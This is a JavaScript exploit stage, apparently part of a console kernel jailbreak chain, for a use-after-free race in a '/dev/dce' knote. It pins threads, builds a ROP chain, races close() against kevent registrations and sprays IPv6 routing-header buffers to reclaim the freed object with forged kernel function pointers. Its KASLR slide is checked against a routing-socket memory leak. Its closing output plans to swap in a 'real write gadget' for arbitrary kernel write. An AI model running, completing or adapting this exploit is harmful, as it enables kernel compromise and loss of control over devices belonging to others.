// F7 STAGE-1 v2: v1 (8 keys) showed race=[0x8] every run => the child close lands AFTER main's burst.
// v2 raises N_KEYS to 24 to lengthen the burst until it still runs when the close fires; the tuning
// signal is race_kevent showing a 0->-1 transition (= close landed mid-burst). Otherwise identical to v1.
// F7 STAGE-1: prove the dce-softc dangling-knote race + 256-zone reclaim SURVIVE on 14.00 using a
// BENIGN, CFI-valid reclaim payload (no wild write). Design: arm the dce-event knote (validated:
// filter -13, ident sel=6), race close(dce_fd) [child thread, dtor 0x808a1ec0 frees O] against a burst
// of fresh kevent EV_ADDs on distinct keys [main] to catch window (b) (lookup->knlist_add straddles the
// free, leaving kn->kn_knlist = freed O+0x30); then spray setsockopt(IPV6_RTHDR,152) forged with the
// LEGIT knlist (kl_lock/kl_unlock = real CFI-valid stubs, kl_lockarg = real mtx) to reclaim O; then
// re-EV_ADD each key -> kqueue_register reads kn->kn_knlist and calls kl_lock(kl_lockarg).
//   SURVIVE + a fire beacon  => race won + reclaim landed + CFI-valid call fired benignly (GO for the
//                               real write: only the controlled-content VA/linchpin then remains).
//   all kevent EINVAL, no crash => race not won this run (benign); re-run / tune.
//   SILENT CRASH (no post-fire beacon) => race won but reclaim MISSED (O held garbage) -> CFI panic.
// Benign-by-construction: losers (no dangle) just EINVAL on a fresh lookup. CONSTRAINT (see handback):
// the per-boot KASLR slide cannot be self-computed mid-chain (leak result is unreadable until poc_main),
// so SLIDE is a this-boot constant, VERIFIED against the F12 leak each run (mismatch => do NOT trust).
// Never reopen /dev/dce for this pid before firing (detach re-lookup panics). Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS_CLOSE = 0x6, SYS_OPEN = 0x5, SYS_SOCKET = 0x61, SYS_SETSOCKOPT = 0x69;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const SYS_THR_NEW = 0x1c7, SYS_THR_EXIT = 0x1af, SYS_CPUSET_SETAFFINITY = 0x1e8;
const AF_ROUTE = 17, SOCK_RAW_L = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40, RTM_HDR = 0x98, SO_USELOOPBACK = 0x40, MSG_DONTWAIT = 0x80;
const LVL_IPV6 = 41, OPT_RTHDR = 51;
const DCE_FILTER = 0xfff3, EV_ADD = 0x0001, SEL = 6;
const CPU_LEVEL_WHICH = 3, CPU_WHICH_TID = 1, CPUSET_SIZE = 0x10, MAIN_CORE = 4, CHILD_CORE = 5;
const N_KEYS = 24;           // v2: longer arm-burst so it is still running when the child close fires
const N_RECLAIM = 8;         // 256-zone forged-knlist holders sprayed to reclaim freed O
const CHILD_DONE = 0xd0c1;
// --- per-boot KASLR (VERIFIED against F12 each run; update only on reboot) ---
const SLIDE = 0x4f960000n;
const KL_LOCK  = 0xffffffff80469310n + SLIDE;  // CFI-valid stub -> knlist_mtx_lock (idx 0x7ea)
const KL_UNLOCK = 0xffffffff80469318n + SLIDE; // CFI-valid stub -> knlist_mtx_unlock (idx 0x7e9)
const KL_ARG   = 0xffffffff830a9238n + SLIDE;  // default knlist mtx; kl_lock does mtx_lock(arg+0x18)
const GUARD_UNSLID = 0xffffffff83b5c310n;      // &__stack_chk_guard (F12 anchor)
// AF_INET, AF_INET6, SOCK_DGRAM, SOL_SOCKET, O_RDWR from core.js.

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const t = native_context.targets;

  // ---- /dev/dce path ----
  const path = malloc(16); const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  // ---- N distinct kevent structs (selector 6, unique low keys) ----
  const kevs = [];
  for (let k = 0; k < N_KEYS; k++) {
    const kv = malloc(0x20);
    for (let i = 0; i < 0x20; i += 8) write64(kv + i, 0n);
    write64(kv + 0x00, (BigInt(SEL) << 48n) | BigInt(k + 1));
    write16(kv + 0x08, DCE_FILTER); write16(kv + 0x0a, EV_ADD);
    kevs.push(kv);
  }

  // ---- forged LEGIT knlist reclaim buffer (152B RTHDR, 256 zone) ----
  const sbuf = malloc(152);
  for (let i = 0; i < 152; i += 8) write64(sbuf + i, 0n);
  write8(sbuf + 1, 0x12); write8(sbuf + 3, 9);          // RTHDR len/segleft (accepted on console)
  write64(sbuf + 0x30, 0n);                              // O+0x30 kl_list SLIST head = empty
  write64(sbuf + 0x38, KL_LOCK);                         // O+0x38 kl_lock  (CFI-valid stub)
  write64(sbuf + 0x40, KL_UNLOCK);                       // O+0x40 kl_unlock (CFI-valid stub)
  write64(sbuf + 0x58, KL_ARG);                          // O+0x58 kl_lockarg (real mtx)
  write32(sbuf + 0x60, 0);                               // O+0x60 kl_autodestroy = 0 (no interior free)

  // ---- F12 RTM_GET (slide self-check only; not used to fill sbuf) ----
  const d = RTM_HDR, g = d + 0x10, au = g + 0x100, msglen = au + 0x100;
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen); write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR); write32(msg + 0x14, 0x13371337);
  write8(msg + d, 0x10); write8(msg + d + 1, AF_INET); write32(msg + d + 4, 0x0100007f);
  write8(msg + g, 0xff); write8(msg + au, 0xff); write8(msg + au + 1, AF_INET6);
  const reply = malloc(0x800);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts, 0n); write64(ts + 8, 2000000n);

  // ---- child ROP: pin CHILD_CORE, close(dce_fd), marker, thr_exit ----
  const child_rop = malloc(0x400), child_stack = malloc(0x100), child_tls = malloc(0x100);
  for (let i = 0; i < 0x100; i += 8) write64(child_tls + i, 0n);
  const marker = malloc(8); write64(marker, 0n);
  const child_mask = malloc(CPUSET_SIZE); write64(child_mask, 0n); write64(child_mask + 8, 0n);
  write8(child_mask + (CHILD_CORE >> 3), 1 << (CHILD_CORE & 7));
  const main_mask = malloc(CPUSET_SIZE); write64(main_mask, 0n); write64(main_mask + 8, 0n);
  write8(main_mask + (MAIN_CORE >> 3), 1 << (MAIN_CORE & 7));
  const thr_param = malloc(0x68); for (let i = 0; i < 0x68; i += 8) write64(thr_param + i, 0n);

  let p = child_rop; const emit = (v) => { write64(p, v); p += 8; };
  const close_fd_slot = [];
  emit(t.pop_rax); emit(SYS_CPUSET_SETAFFINITY); emit(t.pop_rdi); emit(CPU_LEVEL_WHICH);
  emit(t.pop_rsi); emit(CPU_WHICH_TID); emit(t.pop_rdx); emit(-1); emit(t.pop_rcx); emit(CPUSET_SIZE);
  emit(t.pop_r8); emit(child_mask); emit(t.syscall_wrapper);
  emit(t.pop_rax); emit(SYS_CLOSE); emit(t.pop_rdi); close_fd_slot.push(p); emit(0); emit(t.syscall_wrapper);
  emit(t.pop_rdi); emit(marker); emit(t.pop_rax); emit(CHILD_DONE); emit(t.store_rax);
  emit(t.pop_rax); emit(SYS_THR_EXIT); emit(t.pop_rdi); emit(0); emit(t.syscall_wrapper);
  write64(child_stack + 0xe8, child_rop);
  write64(thr_param + 0x00, t.pop_rsp); write64(thr_param + 0x10, child_stack);
  write64(thr_param + 0x18, 0xf0); write64(thr_param + 0x20, child_tls); write64(thr_param + 0x28, 0x100);

  // ---- main call sequence ----
  const calls = [];
  const fsock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW_L, 0]);
  const fopt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const fwr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const fnap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const frd = poc_syscall(SYS_RECVFROM, [0, reply, 0x800, MSG_DONTWAIT, 0, 0]);
  fsock.forward = [{ to: fopt, arg: 0 }, { to: fwr, arg: 0 }, { to: frd, arg: 0 }];
  calls.push(fsock, fopt, fwr, fnap, frd);

  const pin = poc_syscall(SYS_CPUSET_SETAFFINITY, [CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, main_mask]);
  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]); op.store_abs = close_fd_slot;
  const kq = poc_syscall(SYS_KQUEUE, []);
  const spawn = poc_syscall(SYS_THR_NEW, [thr_param, 0x68]);
  calls.push(pin, op, kq, spawn);

  const kqfwd = [];
  const race = [], fire = [];
  for (let k = 0; k < N_KEYS; k++) { const c = poc_syscall(SYS_KEVENT, [0, kevs[k], 1, 0, 0, 0]); race.push(c); kqfwd.push({ to: c, arg: 0 }); calls.push(c); }
  const rsock = [], ropt = [];
  for (let m = 0; m < N_RECLAIM; m++) {
    const sk = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
    const so = poc_syscall(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, sbuf, 152]);
    sk.forward = [{ to: so, arg: 0 }]; rsock.push(sk); ropt.push(so); calls.push(sk, so);
  }
  for (let k = 0; k < N_KEYS; k++) { const c = poc_syscall(SYS_KEVENT, [0, kevs[k], 1, 0, 0, 0]); fire.push(c); kqfwd.push({ to: c, arg: 0 }); calls.push(c); }
  kq.forward = kqfwd;

  // result-slot bookkeeping (slot 0 = getpid): calls are emitted at slots 1..
  st = { backing, marker_off: marker - backing, reply_off: reply - backing };
  st.frd = 5; st.pin = 6; st.op = 7; st.kq = 8; st.spawn = 9;
  st.race0 = 10; st.fire0 = 10 + N_KEYS + 2 * N_RECLAIM;
  return calls;
}

function poc_main() {
  if (!st) { beacon('F7S1', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const mk = stage_view.getUint32(st.marker_off, true) >>> 0;

  // slide self-check from the F12 leak
  const b = new Uint8Array(0x800);
  for (let i = 0; i < 0x800; i++) b[i] = stage_view.getUint8(st.reply_off + i);
  let author = -1;
  for (let i = RTM_HDR; i + 1 < 0x800; i++) { if (b[i] === 0xff && b[i + 1] === 0x1c) { author = i; break; } }
  let slideOK = '?';
  if (author >= 0) {
    let r15 = 0n; for (let k = 7; k >= 0; k--) r15 = (r15 << 8n) | BigInt(b[author + 0xa8 + k] | 0);
    const leaked = r15 - GUARD_UNSLID;
    slideOK = leaked === SLIDE ? `OK(0x${SLIDE.toString(16)})` : `MISMATCH leaked=0x${leaked.toString(16)} const=0x${SLIDE.toString(16)} -> DO NOT TRUST`;
  }
  beacon('F7S1', `open=${slot(st.op)} kqueue=${slot(st.kq)} thr_new=${slot(st.spawn)} child_done=${mk === CHILD_DONE ? 1 : 0} slide=${slideOK}`);
  flush_beacons();

  let race = '', fire = '', fired = 0, einval = 0;
  for (let k = 0; k < N_KEYS; k++) {
    const rc = slot(st.race0 + k), fc = slot(st.fire0 + k);
    race += (k ? ',' : '') + rc; fire += (k ? ',' : '') + fc;
    if (fc === 0) fired++; else if (fc < 0) einval++;
  }
  beacon('F7S1', `race_kevent=[${race}]`); flush_beacons();
  beacon('F7S1', `fire_kevent=[${fire}] (0=fired/survived, <0=EINVAL benign)`); flush_beacons();

  let v;
  if (slideOK.indexOf('MISMATCH') === 0 || slideOK.startsWith('MISMATCH')) v = 'SLIDE stale (reboot?) — forged VAs invalid; update SLIDE and re-run. Did NOT trust this run.';
  else if (fired > 0) v = `GO: ${fired} fire-kevent returned 0 => race WON + 256-zone reclaim landed + CFI-valid kl_lock fired BENIGNLY (survived). The dangling-knote UAF + reclaim path works on 14.00. Next: swap the benign knlist for the real write gadget (0x4277a0) once the controlled-content linchpin VA is in hand.`;
  else {
    const allArmed = race.indexOf('-1') < 0;
    v = allArmed
      ? `race not won: ALL ${N_KEYS} arms succeeded (race=[${race}]) => close still lands AFTER the burst. Raise N_KEYS further to lengthen the burst until race shows a 0->-1 transition. No crash = safe.`
      : `race not won but CLOSE LANDED MID-BURST (race=[${race}] shows a 0->-1 transition!) => timing overlaps now; keys at the boundary are window-(a) dangling candidates. Re-run repeatedly — a fire should hit soon. No crash = safe.`;
  }
  beacon('F7S1', `VERDICT ${v}`);
  flush_beacons();
}
